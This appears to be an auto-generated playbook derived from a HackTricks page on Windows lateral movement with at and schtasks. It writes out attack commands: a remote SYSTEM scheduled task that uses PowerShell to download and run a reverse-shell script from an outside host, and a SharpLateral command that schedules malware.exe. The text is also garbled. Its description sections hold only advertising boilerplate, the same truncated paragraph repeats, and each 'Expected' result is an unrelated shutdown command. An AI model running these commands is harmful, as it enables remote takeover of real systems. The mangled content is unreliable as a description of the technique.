# AtExec / SchtasksExec

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28627B040B07C4BC`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/lateral-movement/atexec.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/lateral-movement/atexec.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for AtExec / SchtasksExec and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- How Does it works
- How Does it works (command 2)
- How Does it works (command 3)

## Phases

### analysis: How Does it works

At allows to schedule tasks in hosts where you know username/(password/Hash). So, you can use it to execute commands in other hosts and get the output. Using schtasks you need first to create the task and then call it: {% code overflow="wrap" %} {% code overflow="wrap" %} You can also use SharpLateral: {% code overflow="wrap" %} More information about the use of schtasks with silver tickets here. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to supp

```bash
schtasks /create /n  /tr C:\path\executable.exe /sc once /st 00:00 /S  /RU System
schtasks /run /tn  /S
```

**Expected:** At \\victim 11:00:00PM shutdown -r

### analysis: How Does it works (command 2)

At allows to schedule tasks in hosts where you know username/(password/Hash). So, you can use it to execute commands in other hosts and get the output. Using schtasks you need first to create the task and then call it: {% code overflow="wrap" %} {% code overflow="wrap" %} You can also use SharpLateral: {% code overflow="wrap" %} More information about the use of schtasks with silver tickets here. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to supp

```bash
schtasks /create /S dcorp-dc.domain.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "MyNewtask" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.X/InvokePowerShellTcp.ps1''')'"
schtasks /run /tn "MyNewtask" /S dcorp-dc.domain.local
```

**Expected:** At \\victim 11:00:00PM shutdown -r

### analysis: How Does it works (command 3)

At allows to schedule tasks in hosts where you know username/(password/Hash). So, you can use it to execute commands in other hosts and get the output. Using schtasks you need first to create the task and then call it: {% code overflow="wrap" %} {% code overflow="wrap" %} You can also use SharpLateral: {% code overflow="wrap" %} More information about the use of schtasks with silver tickets here. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to supp

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

**Expected:** At \\victim 11:00:00PM shutdown -r

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/lateral-movement/atexec.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/lateral-movement/atexec.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
